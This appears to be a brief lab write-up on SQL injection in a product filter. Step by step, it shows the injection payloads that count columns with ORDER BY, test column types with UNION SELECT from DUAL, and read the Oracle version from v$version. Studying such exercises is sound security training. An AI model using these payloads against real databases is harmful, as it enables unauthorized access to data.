# SQL Injection in Product Filter – Database Version

**Objective:** Retrieve the database version using SQL Injection.

### 1. Determine Number of Columns
```sql
' ORDER BY 1--
' ORDER BY 2--
' ORDER BY 3--
```
**Result:** `ORDER BY 3` causes an error. Therefore, there are **2 columns**.

### 2. Identify Data Types
```sql
' UNION SELECT 'a', 'a' FROM DUAL--
```
**Result:** Both columns accept string values. (`DUAL` is Oracle-specific.)

### 3. Retrieve Database Version
```sql
' UNION SELECT banner, NULL FROM v$version--
```
**Result:** Successfully displayed Oracle database version information.

### Key Takeaways
- `ORDER BY` – Find column count.
- `UNION SELECT` – Identify compatible data types.
- `v$version` – Retrieve Oracle database version.
